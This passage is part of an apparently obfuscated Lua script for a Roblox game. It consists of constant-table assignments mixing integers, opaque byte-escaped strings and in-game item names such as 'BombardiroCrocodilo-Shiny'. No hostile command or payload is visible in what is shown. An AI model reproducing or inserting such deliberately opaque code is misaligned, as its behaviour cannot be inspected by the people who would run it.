                hX[206] = "StaticSpeakerman-Shiny";
                hX[818], hX[207], hX[604], hX[412] = "\xf0\xc5=\x8eӛqɚ9\xc4\t\xc2\xf5Q\xc4\x14]\xbbX\xa1\xa3\x85&\x88x\xf1", 168, "#^3^\xbc\xb0\xaa\xecf\xbc\x16\x94\xbd\xf0\x98U\x93i\xc8A˗\x07@\x8a\xd6", "\x8a掁\xec1H\xa4ָL\xb3|\x88\x8f\n\xc5\xfc*\xd9_X";
                hX[211] = 23766198233915;
                hX[668], hX[473], hX[466], hX[995], hX[701] = "\xb4\x04\xdf\xee\xfa\xa2\xfdԶmk#\x89\xfb\xb4\x8b\xa3ϕA\x11\xb2", 31580094380401, "K\x05\xf0r\xbc{fPL\x01+^\xf4jI\x9f\xe1\x02\xc9?", 27116098777426, 39599292434;
                hX[208] = "ShieldCameraman-Shiny";
                hX[640], hX[209] = "Muƥ\x8c+\x13\x03\x83\x82\x143\x1c\x8d݆hk\x85np3B;\xd4,", 174;
                hX[213] = 16992302341864;
                hX[210] = "TitanSpeakerman3";
                hX[211], hX[427], hX[622], hX[770], hX[740] = 175, 3207005537749, "8XS\x8a\x11\x88x\x9d9oiK!\x16\xdcx", "V\x16\xca\xe5\xa9\xf4c\x13li%b\xc0\x86\xcd\x12\xcbX9\xd8\xcdG\xebM9\xf3˸", "NF\x99\xfd΢^\x82\xf6\\>\x07\x19\x9e\xaa[ՆDz\x82^";
                hX[212] = "CyberTitanCameraman-Shiny";
                hX[935], hX[213], hX[341], hX[591] = 33900309708202, 176, 17526881263585, 1278156751443;
                hX[214] = "HamburgerTVMan-Shiny";
                hX[215] = 177;
                hX[216] = "BombardiroCrocodilo-Shiny";
                hX[217] = 180;
                hX[218] = "TitanSamuraiSpeakerwoman-Shiny";
                hX[219] = 181;
                hX[406], hX[1049], hX[264], hX[377] = "r\xee\xe4B\xa0\xd3\x12\xac\xc0\xf3=\x01p]\xb2\x8b\x7fț\xef\xfa5\xe7\xa4", 22029819897874, "n\xe0\x9d\x0c\xad\xd9\xe6_\xf6\xfc\xa8A\x0f\xf1\xffs\x18\n\xc1\x0fgR", 6270119332711;
                hX[450], hX[530] = "J$u\x92\x8e\x8c`s\x85\xaf\xc1_Q\xad!9!\xc3/\x0b \xa8\xb9\x01", "\x89}\xfd\xcdE\x9cpZK\xf5\xca$\x10\xe6\xe5\x8c\xe5\xe5\xd7=7\xd1搝\xff";
                hX[225] = 1437784834717;
                hX[221] = 182;
                hX[223] = 185;
                hX[326], hX[567], hX[799] = "[\xc2\x81\x02\x1f_/\x1e\xc9̊\x94\xe9Z$L\xed\\\xa2", 3477532608083, 5874193042095;
                hX[225], hX[1041], hX[886] = 190, 6476254530503, "\xe1\x15ۑ\x9f\xf0\x06\x10\xb1\xadǒS";
                hX[227] = 195;
                hX[481], hX[776], hX[478] = 27559285125665, "J}*{r\x8aU{\xf2\xec\xcd\xfa\x89\xff\x12I\x1b\x064\xf7gҴ\xcd ", "\x89F\xdb\xc2\x8aj\x8fG\x8d\x8d\xa9\xddRʤ\xe1\xceI";
                hX[231] = 23712032451361;
                hX[229] = 208;
                hX[1043], hX[231] = 9931976856080, 209;
                hX[233] = 210;
                hX[719], hX[330] = 30927395076161, "\x00\x8cb}\x16.\x96\x9d1*\xad\xcfOh\xf9pJ\x10";
                hX[237] = 6495825595344;
                hX[1120], hX[300], hX[767] = "i\xa9\xe6\xba\xf1\xde_\x01\x0c\x98\xe0\x8a\xd5GK}x", "\xb8}م\x03\xaf\xa6\x83j\x90#\x92\xa1N\xb39Aj_", 28135031730989;
                hX[235] = 211;
                hX[239] = 21431007291131;
                hX[692], hX[237], hX[433], hX[524] = "\xe4\x83\x19\x02\xfe\xe0]\xab\xa7g\xa2\xfd\xa1\xb5\x03\x95L\xa9j\xe4L", 219, 20532554507609, "օ\x1eL\xef\x00\x80\x04\xb7\x87Y_\x0f\x86\xf4\xa6\xa0\xf1<\x1f.\x12\xb9|\x1a\xb4\x91\xcf\xf3\xa0\xa6";
                hX[241] = 22066156431395;
                hX[1016], hX[239], hX[364] = "ࣔ\xb7\x90o\x96\x96Eƈ\rr\x18D", 224, "\xc7pUu\xaa\x1dӡ\xb2Z6\xee\xe0xh\xee\xc2n\xc1mQ";
                hX[243] = 25710253190852;
                hX[436], hX[241] = "a\x8c\xe2\x8fX\x9fk\x93\xe6[d\x1b\x9e\x00?dn\xce\xc1\xf8\xf9\xbd", 232;
                hX[245] = 11553648416004;
                hX[957], hX[243] = 7413050281339, 233;
                hX[245], hX[414] = 234, "\xe7l\x97\xda*\x87\x842r\xa8\xef\xd0\x1cToҲ\x9b\xf5\x82\t\xad\xabx";
                hX[249] = 7114729491697;
                hX[879], hX[280] = 21014913328697, "\xea\xed\xf8\x9d,l\xb1\xfd1;\xc9\xf6\xa2\xe3m\x1d$\xf9\xa4\xb7\x17\xa7Aֺ\x1e\x99\xd4\xdf";
                hX[247] = 236;
                hX[253] = 24092728781779;
                hX[1067], hX[249] = 22818652973441, 241;
                hX[955], hX[288] = 32247274912424, "6K\xb0\xfa$\x9c\xd8\xf3\xa4\xe3\x8cZ>\xe6\xc3ކDhtd";
                hX[251] = 246;
                hX[502], hX[253], hX[258] = "\x18\x0bY\x80\xb3\x067\xf7\xc1\xe5\x86\xce\xeb\x00b\x08\xfe\xc6,\t\xbel", 249, "_\xff\xb5_؛\xe6w\xbc\x82\xf3\x1b\xa1\x9fp\x02\xfe\xa8\xf6\x18\xd9\x15";
                hX[649], hX[747] = 19432905581401, 19259823055624;
                hX[255] = 250;
                hX[259] = 18733601301011;
                hX[257] = 250;
                hX[261] = 3083686020507;
                hX[472], hX[788] = "h~d\xe9ʬ\xb3\x18\xd7\x0b\x7f0i", "%\xcaJ\x9e\xfc\x19$\x0e\x08\xd6q\x06\xc3|\x1aS";
                hX[259], hX[1048], hX[1013], hX[619], hX[261] = 255, "V\xe6\xa9'p\xb6g\xcaqC\x89\xdc\x18T\x98\x87\xef\x00L\x7f\xcc1\xf1n\xbb\xfa\x9b\xe2\xe7b\x8c", 5465413028337, 14115535608237, 264;
                hX[363], hX[874], hX[739], hX[566] = 24072388766665, "e\x04p\xfd\x0c\xf6O\xd0ܦ&?\xf2\x99", 6724142976059, "L\xa3\xd8;\x106tx\xf1(ݪ\xa2\xfd\xa8\xb2";
                hX[265] = 30870202578983;
                hX[263] = 277;
                hX[620], hX[844] = "R\xc0\x94s\x95\xf5\xc1\xb8\xd6\x12x\x8d}\x96\xe6\t\x91\xb9$", "'\x85\x11e[\x18\xbb\\\xc6\xf4MÆb(K\xe0\x0fE\x99\xff\xbdx\x06\xdd0\xf2\xf5-";
                hX[1004], hX[1050] = "\x1e[\xf2;[G\xc4B/v\xfa\xecsf\x9f", "\xb0\x0fBɵ֍\x15˔\x00\x80\x10\x8d\xe29\"\xf3\xef6\xb2\xbe}";
                hX[265], hX[878] = 280, "sY6\xc9\xd9&\xb9\x8eJ\xa5\xe9*\x96u\x92";
                hX[269] = 3298191345151;
                hX[267] = 290;
                hX[271] = 3915163240223;
                hX[1097], hX[396], hX[298], hX[269] = 28636689576982, ",\x15\xd3\xc9\xf9\xbfT\x88\xd57\xbf\xb6\xbeZz: r\xcaJ\xd5òͷ\xb1\xf6", "\xeb\xa5]\x91\n\x1c\xc4A\x04\xe4υ\xd5y\xad\x16 \x90\\\xe4\x10T\x94", 292;
                hX[703], hX[271], hX[732] = 200872575069, 305, "\xa0\x0fײܭ\x00\x10\x18,\xc3\xe37\xffU";
                hX[275] = 20290493687016;
                hX[273] = 309;
                hX[533], hX[275] = 4190855628703, 314;
                hX[277] = 314;
                hX[281] = 10160464695931;
                hX[279] = 331;
                hX[281], hX[553] = 331, 21452936046341;
                hX[285] = 10146448527988;
                hX[705], hX[1051] = 10739636097929, 6200851024711;
                hX[283] = 333;
                hX[287] = 11598249547032;
                hX[426], hX[285] = "\x7f\x8b\x8d\xd3s\xcdv%\xc2Z^\xf9\x15\xda\xf9\x80\xdaƮ", 338;
                hX[289] = 6676269157412;
                hX[287], hX[571], hX[544], hX[779], hX[664] = 356, 5969011165915, "\xaed\xa2#\xf4o\t\x9a]\xd0N\x15\x99\xf0C\x0f\xf5Q-", 11418785977541, "\x00eT\xf8\xa2\xad\xc0\x1fI\x80닳h\xdb>Dԝ\x08\xee\x04)ia\xf1\x80Tu";
                hX[409], hX[1104] = 21423161091831, "\x1c\xbfn`\xa1\x81\x1e\x1b3\x0e\xa2c9\xac\xd0~\x01=\x8a";
                hX[291] = 34634201202431;
                hX[670], hX[289] = "zm_\xf0\"۪\xe0S\xa0@\xd9\"\x81[\xb9", 360;
                hX[293] = 125909893178;
                hX[708], hX[291], hX[332], hX[695] = "\xaeu\xb0Ahz\xdc\x15\x03\x10E\x999\x92.\xb4d\xf1;\xf0\xf6\xaa\x14", 361, "ʍ\xd8\xe8\x81Y\xcd\xcah\x1a\xd4\x0e7\xc5\xc7\xcb\xfb\x9b\x0b \xb8", 21777660323741;
                hX[293], hX[383] = 361, 4266414163906;
                hX[297] = 11662883132726;
                hX[295] = 376;
                hX[299] = 6621735488523;
                hX[552], hX[297] = "\xe0\xda\x05\xeb\x9d\xd9\xc5c\x98\xf6^]\xe0\xe4\xea\x9d\x11\xb3*\xd1\x00\xa3t\x97E", 382;
                hX[934], hX[724] = "9YZ\x8c0\xd9\xc7h\xc1\r\xa1\x84F-\xd0`\xe5\x0bھ\x99\xf7\x90,\x0c\x0bluw\x17", "\x07\xce\xe2)^\x18jg\xf5\x02\x9c\n\xe4\x9c\xd2\xc4\xfa\xa9\xcf";
                hX[910], hX[936], hX[299] = "\n\xe4\x85O\xe8\r\xc4\xd1E'\x01\xf9F\xd4h\xf9\xd8\xcf\xc6\t(", "\xfc\xba\xad\x02 I\\0P\xb5xf\xeb\xd4\"T\x1fb\x14\x1f", 395;
                hX[301] = 400;
                hX[303] = 414;
                hX[305] = 421;
                hX[309] = 24596529097917;
                hX[307] = 421;
                hX[309], hX[468] = 427, "\xb6&+\xac\xee(\xedo\x9d\x1e\xd8\xdc+\x02Ռ\x13\xf1";
                hX[653], hX[786] = 24135999499239, "\xc6p\xb5[(\xa0\xd8\x10\xe5`_\xdf\x0e΋~,\xdb\xf3\x11h)\x83hV";
                hX[311] = 446;
                hX[315] = 13504885774480;
                hX[313] = 446;
                hX[317] = 27242326733197;
                hX[525], hX[354], hX[315] = 16104436276555, "\xcf\xc9&\x10NGa\xfd(<\x01\xfa\xa0\xfc\n\xfa\x0e\xa5ĺ", 448;
                hX[395], hX[317] = 21888037873616, 452;
                hX[319] = 465;
                hX[321] = 472;
                hX[325] = 7161716182278;
                hX[327] = 27924317549259;
                hX[325], hX[774] = 476, "\x82\n\xe9\xf4\xab\x0c\xe0PD1\xeb\xb3y\xb4#\xf3S\x06\x9a\x9bo\xb7\x15";
                hX[323] = 473;
                hX[329] = 19282515403539;
                hX[802], hX[327], hX[921], hX[336] = "\xc2\x13\x8f\x96\x80Ld\x18\x9f4\xc9\x0bs\xeb\xeaN\xbe\xc0\x06\xde2\xad", 479, 6465668287426, "x\xa0\xf5\xc6\xe3+\xe5Ɩ\xe9\x1e\xe7W\xb5Mh\xa0\x81\xfbm\xc3\xc1}\x13\xee\x8e3:\x9a.";
                hX[569], hX[976] = 32500783004446, "\xa5\x1aW\x1f[\xf9e'E\rB\xdd\xdb\xd0\xeeQiؙ:\xe3\xe0\xdbP";
                hX[331] = 10459907527430;
                hX[650], hX[329], hX[616] = "\x03E\xe0oC\xa58\xd8\xdc\xff\xf47\x1f\xd8\x01\x7f\x0e", 479, "\xe0\x8b\x1c\xa29\"\xf3\x8a\xc9r\x19\x83\x82*\xa5\xed\xc7\"\r\xf5\xe9\x1e\xfbl f";
                hX[894], hX[331] = "\x7fډM\x17|\xc7tm\xc9\xe9/.\x05-", 482;
                hX[333] = 483;
                hX[335] = 488;
                hX[973], hX[1090], hX[456] = 23804126407500, "\x1ch]b\xaa\x81\xf1\xe7\xf8\xe7\xef\x08\x1f\x19J\xd5", "\xab\xbf\x84<?qȯ$\x9eܤ\x00\x94A\xe6t\x9eʍ\xedN\xdb;\x8f";
                hX[337] = 490;
                hX[339] = 497;
                hX[343] = 5726493821546;
                hX[341] = 498;
                hX[345] = 9637392486791;
                hX[343], hX[345], hX[858] = 501, 509, "%\xaav1\xac\xa9\x02\xa3\xca\x15\xe8\xfan[\x8e\xd9\xcf\xe7\x04";
                hX[349] = 17324743368579;
                hX[347] = 509;
                hX[351] = 16313661644204;
                hX[349], hX[387] = 515, 12681946715921;
                hX[353] = 29869496940117;
                hX[637], hX[434], hX[351] = 13377614551125, "/{\x80\x93IX\x7f\xe2\xd7\xfd\x93\x8f#\x80\xach\xa9\x07\x97A", 519;
                hX[538], hX[353] = "\x9d\xb1\xfbU\xe7W \xfb}d\xee\xf7\x13\xd8\xc1\xeb\xf4\xb1F\xd4oS\xc1\x13\xfa\xcd/\x15\x91", 522;
                hX[355] = 527;
                hX[359] = 6348007984012;
                hX[357] = 536;
                hX[361] = 24072388766665;
                hX[363] = 25598399884944;
                hX[361], hX[359] = 544, 541;
                hX[363], hX[796] = 547, "[\xadsᇟ\xff{\x07\xf7\xe4\x84\x12\xb2x'\xb5";
                hX[367] = 21220005357209;
                hX[365] = 551;
                hX[369] = 17325548953475;
                hX[367], hX[644], hX[394] = 553, "\x93\x17\x08\xf7ۮ\x9f38\xa5\xe4\xacNQ\x1f\x8b}t\xbd\x97\xf5i.\x83P", "i\x1d+Ȝ\x17\x8a\xa9֬Xw?\x11\xeaM\x89\x84\na\xe0\xbb?R";
                hX[422], hX[369] = "\x88]\xea2\xe2gR", 562;
                hX[371] = 562;
                hX[375] = 6270119332711;
                hX[680], hX[1087], hX[449] = "\xe5)\xe13\x98Qݖs\x9dE\x84\xbfF?3\xac\xf4\x80.", 32101888309860, 18215467393314;
                hX[373] = 566;
                hX[895], hX[511] = 29927350007408, 13471952967809;
                hX[375], hX[413] = 573, 5320932067757;
                hX[377] = 580;
                hX[381] = 4266414163906;
                hX[381], hX[601] = 582, 10842294719416;
                hX[379] = 581;
                hX[385] = 12681946715921;
                hX[415], hX[678] = 2552450647204, "\x98\xac6M\xa10\xa9!\xa96=\xdf\r\x04";
                hX[383] = 599;
                hX[385], hX[403] = 616, 11785768605040;
                hX[389] = 32788150762404;
                hX[387] = 619;
                hX[391] = 31964462119460;
                hX[389], hX[557] = 621, 21776500877212;
                hX[393] = 21888037873616;
                hX[482], hX[391] = "\x08\xe4a\xd9\xd2(Y\x96\xee\xf9\x14\x88A\xbdꝆ\xfdF\x1c", 633;
                hX[859], hX[393] = 25248191032813, 633;
                hX[395] = 638;
                hX[399] = 17454066982847;
                hX[397] = 653;
                hX[401] = 11785768605040;
                hX[1039], hX[399], hX[1007], hX[596] = 32529342200619, 655, 27979712754405, "\xf0\xed(N]Ն\xb2\xaf\xeb\xea\xde\xc5\x17K\xd8Ό\x0f\x00\xc4\xcb\x0c";
                hX[615], hX[401] = 25313811836427, 670;
                hX[403] = 676;
                hX[405] = 685;
                hX[407] = 687;
                hX[411] = 5320932067757;
                hX[409] = 689;
                hX[411], hX[690] = 690, "L\xf3*yV\xd1\xcet\xae\xed˹\xe0UqEk\xbe\xa8(Uܹo0X";
                hX[413] = 704;
                hX[417] = 22771585345899;
                hX[415] = 710;
                hX[868], hX[1014] = "\xbcӊ\xfd\x07H\x96\xa4o{\x8c\xdak\x0f\xf1\t0a\xa0U\x04\xbf\xab\x8f\xf0", "\xb8\xd6\xf3\xd7\x14ݏ\xa7\xb8\x0fF\xf45\xda\t\xfb\xfc\xac\x16\x8b\xaa";
                hX[677], hX[1098], hX[417] = 12742172743469, "\xc0ᛱ\xa0QU\xc3nD\xb5P\x99\xa8\x8f\x1c(\x05Σu", 741;
                hX[421] = 10142582067827;
                hX[419] = 752;
                hX[1058], hX[421] = "=1w\x1fle\x90\xd8|Yv\x9f\xde\x02\xdbp\r@", 762;
                hX[425] = 3207005537749;
                hX[423] = 799;
                hX[902], hX[510] = "\x8d\xa3\xba_\xf6?\xe1\x08\xec\xcdh\x01\x1c\xf5", "\xdb\"(e\n\x97\x8fţa\xdeM\xb8\x9e\x91\x04\x00$\x8e";
                hX[598], hX[425] = "\xe0\x9fʙȉ\xad\xb1\x8b\xae\x85_5\x96\xaf\xe6\xe4\x14w\r\xeft\x14", 812;
                hX[429] = 32879607364558;
                hX[427] = 848;
                hX[429], hX[848] = 890, "|\xe6\x98*\x96\x0cl\xf2\x17p\xcd\xe7\x14&<\x93ݚ\x1ak\x89\xe6Cl\xa8\x8a\x06$4\xd8";
                hX[431] = 904;
                hX[435] = 23177586698792;
                hX[433] = 934;
                hX[435], hX[592] = 960, "\xb2%\xd1;ӫ\x87\x1daP\x89\x04M\xf35\x04\x9f\xf8\x11\x9ao";
                hX[948], hX[787], hX[532] = "~\xef4\xc0\xb4\xb6Y\x0fXV\xb8\xf4\xd2", 26716323754136, "\xf5M\x06v@\x06{\xfd(V";
                hX[439] = 17149808189234;
                hX[437] = 965;
                hX[441] = 5533520677392;
                hX[518], hX[439], hX[654], hX[715] = "\x18G-\xfb\xcc\x7fss\xa1\x9a\x8fM\xd6T]\x8d", 1003, "d\x8aYA\x02'y\x9f\xe0l\xb4\xe43z\x87\xb0\xb9\xa7\xcf\xf5\xdab\xc7", 12010342716888;
                hX[469], hX[1035], hX[441] = 34651139817223, 21926705637346, 1007;
                hX[443] = 1028;
                hX[447] = 18215467393314;
                hX[445] = 1101;
                hX[449] = 7312846245197;
                hX[451] = 19617420059567;
                hX[541], hX[447] = 20936293721621, 1123;
                hX[986], hX[501], hX[449] = "G\x86\x90\x9co\xe3RИ\xc0!\xcc^2\xdb", 7419783105919, 1128;
                hX[652], hX[768], hX[713] = "\x98\x02\x8b\xff\xe8\xcb+\x15\xd4*\x80\xf4\x96\x04I\xf7\xa2", "6NqF\x14,\xea\xf0\x80׻Q\xc0N \x1f", 6374043536280;
                hX[803], hX[451], hX[1140] = 30437490210653, 1189, "N\x80\xd2\x18\xba\x08\xf7\xf2\xe8\xff\x04_tnive\x01\x80";
                hX[453] = 1230;
                hX[455] = 1239;
                hX[459] = 8596491620259;
                hX[457] = 1241;
                hX[459], hX[1005] = 1247, 17160146640694;
                hX[461] = 1251;
                hX[463] = 1277;
                hX[465] = 1280;
                hX[469] = 11900865009061;
                hX[467] = 1284;
                hX[469], hX[1015] = 1304, 10305119523518;
                hX[473] = 4787699779765;
                hX[471] = 1304;
                hX[665], hX[473] = 18751857222172, 1326;
                hX[475] = 1340;
                hX[479] = 27559285125665;
                hX[477] = 1373;
                hX[1040], hX[479] = "\xf7]8(5(k\x1f\x9c[+\x8f\xa0", 1444;
                hX[488], hX[536] = "򠐓\xd2\x1a\x86\xd3\x17\n\xe6\x12\x18\x06\xbf\x8bl\r\x0b\x01\xdc\xcaep\xd2\xf1", "]?\xf9\xe8\x8e\xea=\xe8\x04\xadj3w\xd5\xe5i\xbdG$\x1fY\xf2";
                hX[481] = 1478;
                hX[485] = 4034515027798;
                hX[483] = 1481;
                hX[487] = 30453298968420;
                hX[939], hX[485] = 14157444536768, 1481;
                hX[704], hX[487] = "\xed\x9c2E\xd0oT\nU\xdd\xd7㙾\x7f", 1577;
                hX[763], hX[745] = 19441772569437, 30572545341340;
                hX[489] = 1618;
                hX[491] = 1630;
                hX[1138], hX[643] = ")\x91\x05\xae\xa9\xbe\x9brG\x8c\x853\xee\xf4\x97\xbf\xcd\x15\x88\xbbe%\x9a,\x87\xaa\x9b", 25945227980593;
                hX[493] = 1744;
                hX[497] = 24907337002318;
                hX[771], hX[594] = 20917013194252, "e\x82\xfcR\xaf\x9e8\xee\xba{\x1f+Y\x92ì\xfa\xf7o\x9a\x15;\x91\xd9\xe8B";
                hX[495] = 1751;
                hX[497], hX[635] = 1768, 512965050606;
                hX[501] = 16673662033492;
                hX[499] = 1781;
                hX[1146], hX[501] = "*\xd9޸\x95K\xce\x06\x14N\x05P", 1784;
                hX[505] = 3304499004930;
                hX[503] = 1828;
                hX[507] = 3502931330655;
                hX[595], hX[989], hX[505] = 27382495523278, 319243124884, 1829;
                hX[511] = 10617345250128;
                hX[507], hX[542] = 1865, "\x11r\xbe!J\xed\x80Jfg\x08t)t\x07g\xc9\xdfA\x11\xff";
                hX[509] = 1868;
                hX[513] = 23120351390222;
                hX[515] = 28467510391752;
                hX[943], hX[511], hX[513] = 19507910468476, 1894, 1905;
                hX[515], hX[1062] = 1910, "\xf0\xd2\x01\xb9\x94\x13\x16\xdds\x0fNd0\xd6\x7fk#\xeb\xb1/*\x14";
                hX[517] = 1941;
                hX[519] = 1949;
                hX[521] = 1992;
                hX[523] = 1994;
                hX[525] = 2015;
                hX[527] = 2033;
                hX[529] = 2068;
                hX[531] = 2070;
                hX[535] = 20358903768328;
                hX[533] = 2076;
                hX[537] = 18644171301353;
                hX[1053], hX[535], hX[820] = 4456777762843, 2121, "\x17\x81\x948\x9b\x88\xa2\xb9]\x13\x15\xd4T\x12\x9d#";
                hX[780], hX[537] = "\x88\xe8\x00%\x0b\x85\xa8\xaf\x08\xfcU\x05K\xaeO2\xdeT\xacF\xf3", 2133;
                hX[541] = 12733816805161;
                hX[539] = 2146;
                hX[543] = 10706092626809;
                hX[541], hX[845] = 2156, 22435538872527;
                hX[543], hX[1118] = 2198, "\xfa'\x1fߵ\x01\x13\xfa\x06\xe2\xc2\xcc\xe1\xf7";
                hX[547] = 16768331832960;
                hX[610], hX[1086] = "\xa0\x88\xc4\xe9d\x0c\xb9\x91SCL\xc4z\xb2\xc2\x9a~WRj\xf9H", "c\x17\xd9\xce\x15\xc1\x96Nb*#\xfc";
                hX[545] = 2198;
                hX[1001], hX[969], hX[547] = 6089171208979, 22747406690656, 2204;
                hX[549] = 2238;
                hX[555] = 21776500877212;
                hX[551] = 2313;
                hX[553] = 2347;
                hX[685], hX[804] = 5378839103944, "<-\xb5?6\x84\xf3(%Xy\xd6hZk\x16\xcd\x12";
                hX[555], hX[671], hX[766] = 2442, 22612733012257, "\xbc44\xefE\x95\xc1P\x94\x98g*\xa5\x17,ao\xb6\xe7i";
                hX[557] = 2456;
                hX[559] = 2496;
                hX[561] = 2535;
                hX[563] = 2623;
                hX[565] = 2682;
                hX[567] = 2720;
                hX[569] = 2732;
                hX[571] = 2741;
                hX[573] = 2754;
                hX[693], hX[1121], hX[625] = 6601165655041, 12014842910170, 8127447502536;
                hX[575] = 2855;
                hX[577] = 2869;
                hX[581] = 30901649258549;
                hX[579] = 2924;
                hX[581], hX[707] = 3105, 9203187519677;
                hX[585] = 28672049706023;
                hX[758], hX[755] = "\xf3\xbd^\x10\xa28#\x1f,\x99̮\xde\xd3K\xfb`\x04>\x10qy\x9e`", 32600987532109;
                hX[587] = 23191639878191;
                hX[583] = 3107;
                hX[585], hX[785] = 3119, 22439571073233;
                hX[589] = 1278156751443;
                hX[999], hX[699] = 32836608277434, 19978780206167;
                hX[587], hX[931], hX[589] = 3165, 9062979309692, 3175;
                hX[914], hX[1089] = "\xff41p\x1c~\xd4\xc9D\xad+\x9fl\x06L\xff\xb4\x9e!", 19920142230588;
                hX[591] = 3205;
                hX[593] = 3211;
                hX[597] = 29417785357698;
                hX[595] = 3224;
                hX[805], hX[597] = 30716707665887, 3283;
                hX[601] = 7776075714085;
                hX[599] = 3374;
                hX[603] = 6967230057644;
                hX[734], hX[726], hX[601] = "\xe3\xd1h=\xb5=kf9&\xeb\x06@\xef\x9dʺ\xe5", "9\xe9a\x00Y\x06\xf6\x86\xbe\xafy\\D\x8d", 3395;
                hX[605] = 21548387346226;
                hX[913], hX[603] = 33418831772873, 3416;
                hX[607] = 3860875790085;
                hX[605], hX[762] = 3423, "\x9c\xaa\x1b\xff\xf7F\x8f\x04\x8f\xa0\xea6\xe9R\xb8\xc5(\xbc\xfa+";
                hX[607], hX[918], hX[814] = 3429, "j\xb5r\x86\xdd\xf8\x17\x87@ŉ\xedX\x96􄒃I", "\xcao\x08ɍ\xeb\x85\x07<\x96#\xdcd\xd9#\xf4\x11\x15\x89\x0cZ";
                hX[609] = 3456;
                hX[611] = 3596;
                hX[615] = 7049271938258;
                hX[613] = 3642;
                hX[777], hX[615] = 32927355911140, 3683;
                hX[617] = 3720;
                hX[621] = 15270318971846;
                hX[619] = 3723;
                hX[623] = 8127447502536;
                hX[641], hX[621], hX[1064] = 10745588929419, 3736, "\x92\xc1tD\xc8\x06\x97\xbb\xd2Z\xcb\xe8ܻ\x149M8\x9d{\xae\x80x\x11\xb0";
                hX[689], hX[725], hX[623] = 2236339700753, 31138669230244, 3766;
                hX[627] = 18747851579930;
                hX[625] = 3853;
                hX[808], hX[627], hX[865] = "\xf1)g\xd4.ō\x85ʷ=", 3906, 20501309138250;
                hX[752], hX[974] = "\x89\xa6\x10t\xe5M\xbd\xf2''\xa2\x08\x0b3\xe5-;r3\xc0\xa5\xf2\x97", "ۄ\x99\xed\xdb$\x93d\xa5Q\xfd\xad\xe13\x82\xeb\x0e*\x92\xa9\xf4\x12\xd3";
                hX[629] = 3985;
                hX[631] = 4026;
                hX[633] = 4064;
                hX[637] = 13446311073909;
                hX[635] = 4106;
                hX[849], hX[637] = 5065916205367, 4133;
                hX[641] = 25945227980593;
                hX[639] = 4162;
                hX[675], hX[641] = 14098696231333, 4202;
                hX[643] = 4268;
                hX[647] = 19432905581401;
                hX[645] = 4319;
                hX[649] = 32355228121818;
                hX[1029], hX[711] = 33306951318677, 30172541679330;
                hX[649], hX[647] = 4494, 4443;
                hX[653] = 28491787170771;
                hX[651] = 4495;
                hX[1094], hX[749] = "\x87\xc6h*\x19\x11\xe3\x06\xa1\r\x0e\xedD\x81\xa73\xf8C\xdd\x11\x17", 25999821877067;
                hX[748], hX[653] = "\xc5N\xa1S\x1b\xb9O\x17\x02\x17\xd2\x12\xe4?umw\xc6\xd1\xc5\xf7f\x87", 4504;
                hX[657] = 10975781491702;
                hX[655] = 4636;
                hX[659] = 22725200439638;
                hX[753], hX[657] = 8202141634283, 4650;
                hX[659], hX[1125] = 4657, 26975898497297;
                hX[663] = 18751857222172;
                hX[661] = 4853;
                hX[663], hX[1083] = 4973, 10315261776579;
                hX[665] = 5000;
                hX[667] = 5064;
                hX[669] = 5192;
                hX[833], hX[926] = 3963447052085, "\x91\xfd\xec\xae!J\xb9H\r\x03.\n2\x8d\xff\xbd\x0e!l\xc7ً\xf5\xa9";
                hX[671] = 5375;
                hX[673] = 5416;
                hX[675] = 5533;
                hX[677] = 5553;
                hX[679] = 5566;
                hX[683] = 5378839103944;
                hX[681] = 5592;
                hX[685] = 1157307253274;
                hX[714], hX[683] = "\xa1ˉ\xb8Ԡ\xd12\x1a\x9f+\x9d:\x0e\xb8\"\xa0\xb3\xa7f\xb5q\x1b", 5596;
                hX[687] = 2236339700753;
                hX[789], hX[905] = 27282717356448, 11736423978329;
                hX[685], hX[1102] = 5646, "9\xb7\xc9\x13`Vb\xb3ǉ\xb3[\x1f}\x03\x17\xd9 a1";
                hX[687], hX[920] = 5698, "fّ\xd3\xe3\x92S\xf1\xe2\xda\xf8\x95\xf9\xcbQ\xcc";
                hX[689] = 5764;
                hX[693] = 21777660323741;
                hX[691] = 5781;
                hX[1008], hX[1092] = "\xffU=e\xe6oKd\x1c1\x88\xcc%\x8a:\x1b\x98\x13VL\x86d", "\x9c\x16oJ\x83Zu\xf0\x83 ms\x1304\x93=\xaa\xc4\x14";
                hX[834], hX[830], hX[1137], hX[693] = "˗}\xc5\x172a\x9f\x90xl\x1d)\x8dh7\xf9\x97Y\x19\xb5", "7\xf8\x94\x9e\xc8\x05\x93\xd4z\x87\xac\x9c\xce\xf5/\\\x00", 26475490684968, 5857;
                hX[695] = 5883;
                hX[697] = 5883;
                hX[699] = 5916;
                hX[701] = 5956;
                hX[703] = 6041;
                hX[705] = 6095;
                hX[707] = 6188;
                hX[709] = 6192;
                hX[711] = 6266;
                hX[713] = 6289;
                hX[715] = 6297;
                hX[717] = 6387;
                hX[719] = 6434;
                hX[723] = 31138669230244;
                hX[721] = 6457;
                hX[1052], hX[723] = "\x90\xea\x17 \x92E\xc5w\xcb\xe9\xfe\xed];t\xad\xb7\x07\x96\xd3\x19n", 6484;
                hX[727] = 5528843487758;
                hX[725] = 6492;
                hX[727], hX[987] = 6496, 12097843041793;
                hX[729] = 6515;
                hX[731] = 6567;
                hX[733] = 6596;
                hX[735] = 6600;
                hX[737] = 6618;
                hX[741] = 24842514623792;
                hX[739] = 6626;
                hX[743] = 30572545341340;
                hX[991], hX[741] = 32499532282653, 6638;
                hX[745] = 19259823055624;
                hX[922], hX[743] = "\xf2\x9f\xb2å\x00\xdfc4<e\xb60\x9aM\x05", 6641;
                hX[747] = 25999821877067;
                hX[896], hX[745] = "\x92\xe22$H\xfa!\xf7\xf0:e_\xfb\x96\xc0@\xac\xcaܤ", 6665;
                hX[1127], hX[899], hX[1109], hX[747] = 28264667181929, 33386831527098, 7070189587676, 6716;
                hX[749] = 6716;
                hX[751] = 6814;
                hX[753] = 6882;
                hX[755] = 6894;
                hX[757] = 6936;
                hX[1081], hX[1022] = 15360965925873, "\x97\xab]\x92\x18\xb4\xe0\x84\xafO\xce\xdb+";
                hX[759] = 7007;
                hX[761] = 7052;
                hX[763] = 7111;
                hX[765] = 7173;
                hX[767] = 7179;
                hX[769] = 7222;
                hX[771] = 7226;
                hX[773] = 7242;
                hX[775] = 7417;
                hX[777] = 7478;
                hX[783] = 22439571073233;
                hX[779] = 7628;
                hX[781] = 7631;
                hX[785] = 7738;
                hX[783], hX[815] = 7648, 22715082795345;
                hX[787] = 7764;
                hX[789] = 7786;
                hX[793] = 21264687589038;
                hX[791] = 7824;
                hX[795] = 16556506258973;
